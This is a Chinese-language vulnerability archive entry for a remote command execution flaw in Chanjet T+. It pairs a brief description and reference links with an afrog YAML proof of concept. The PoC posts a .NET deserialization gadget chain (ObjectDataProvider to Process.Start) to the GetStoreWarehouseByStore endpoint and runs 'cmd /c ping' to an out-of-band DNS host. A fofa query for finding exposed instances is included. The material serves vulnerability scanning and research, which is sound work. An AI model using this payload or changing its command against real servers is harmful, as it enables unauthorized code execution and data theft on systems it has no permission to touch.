---
title: 'chanjet-tplus-rce: 畅捷通 T+ 远程命令执行'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: chanjet-tplus
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/chanjet-tplus-rce.yaml
biupoc_url: https://poc.biu.life/ti/-2rQeaTsJVRh6B_EQymgnkqWjuDPqFrTLLtcGhbi1ausuDx4feAqZQrfqdk_Ko8mIxoQEBryw19AP_PloTuZRsLDy4MiTCiwYoQ6RzU
references:
- https://zhuanlan.zhihu.com/p/647590979
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E7%94%A8%E5%8F%8B-%E7%95%85%E6%8D%B7%E9%80%9AT+-GetStoreWarehouseByStore-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.h3c.com/cn/d_202309/1931001_30003_0.htm
- https://www.cnblogs.com/pursue-security/p/17703915.html
- https://www.lmboke.com/archives/chang-jie-tong-t-rratablecontroller-ufida.t.di.uip.ashx-fan-xu-lie-hua-rcelou-dong
- https://www.anquanke.com/post/id/279174
- https://www.lsgx.com.cn/info/tzgg_info/8371.html
- https://edudigital123.com/article/18386/
- https://blog.csdn.net/m0_62828084/article/details/145728817
- https://cn-sec.com/archives/2578791.html
---

# chanjet-tplus-rce: 畅捷通 T+ 远程命令执行

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-2rQeaTsJVRh6B_EQymgnkqWjuDPqFrTLLtcGhbi1ausuDx4feAqZQrfqdk_Ko8mIxoQEBryw19AP_PloTuZRsLDy4MiTCiwYoQ6RzU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：chanjet-tplus
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

用友畅捷通Tplus存在前台远程代码执行漏洞，攻击者可利用GetStoreWarehouseByStore 方法注入序列化的payload，执行任意命令。最终造成服务器敏感性信息泄露或代码执行。fofa: app="畅捷通-TPlus"

## PoC

```yaml
id: chanjet-tplus-rce

info:
  name: 畅捷通 T+ 远程命令执行
  author: zan8in
  severity: critical
  verified: true
  description: |-
    用友畅捷通Tplus存在前台远程代码执行漏洞，攻击者可利用GetStoreWarehouseByStore 方法注入序列化的payload，执行任意命令。最终造成服务器敏感性信息泄露或代码执行。
    fofa: app="畅捷通-TPlus"
  solutions: |
    畅捷通Tplus 13.0 
    畅捷通Tplus 16.0
  reference:
    - https://mp.weixin.qq.com/s/RjzeOi4JLUL_djBOoQ2sJA
  tags: chanjet,tplus,rce
  created: 2023/07/08

set:
  oob: oob()
  oobDNS: oob.DNS
rules:
  r0:
    request:
      method: POST
      path: /tplus/ajaxpro/Ufida.T.CodeBehind._PriorityLevel,App_Code.ashx?method=GetStoreWarehouseByStore
      headers:
        X-Ajaxpro-Method: GetStoreWarehouseByStore
      body: |
        {
          "storeID":{
            "__type":"System.Windows.Data.ObjectDataProvider, PresentationFramework, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35",
            "MethodName":"Start",
            "ObjectInstance":{
            "__type":"System.Diagnostics.Process, System, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089",
            "StartInfo":{
              "__type":"System.Diagnostics.ProcessStartInfo, System, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089",
              "FileName":"cmd",
              "Arguments":"/c ping {{oobDNS}}"
            }
            }
          }
        }
    expression: oobCheck(oob, oob.ProtocolDNS, 3)
expression: r0()
```

独立文件：[`pocs/2025/2025_chanjet-tplus-rce-畅捷通-t-远程命令执行.yaml`](../../pocs/2025/2025_chanjet-tplus-rce-畅捷通-t-远程命令执行.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/chanjet-tplus-rce.yaml
- https://zhuanlan.zhihu.com/p/647590979
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E7%94%A8%E5%8F%8B-%E7%95%85%E6%8D%B7%E9%80%9AT+-GetStoreWarehouseByStore-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.h3c.com/cn/d_202309/1931001_30003_0.htm
- https://www.cnblogs.com/pursue-security/p/17703915.html
- https://www.lmboke.com/archives/chang-jie-tong-t-rratablecontroller-ufida.t.di.uip.ashx-fan-xu-lie-hua-rcelou-dong
- https://www.anquanke.com/post/id/279174
- https://www.lsgx.com.cn/info/tzgg_info/8371.html
- https://edudigital123.com/article/18386/
- https://blog.csdn.net/m0_62828084/article/details/145728817
- https://cn-sec.com/archives/2578791.html
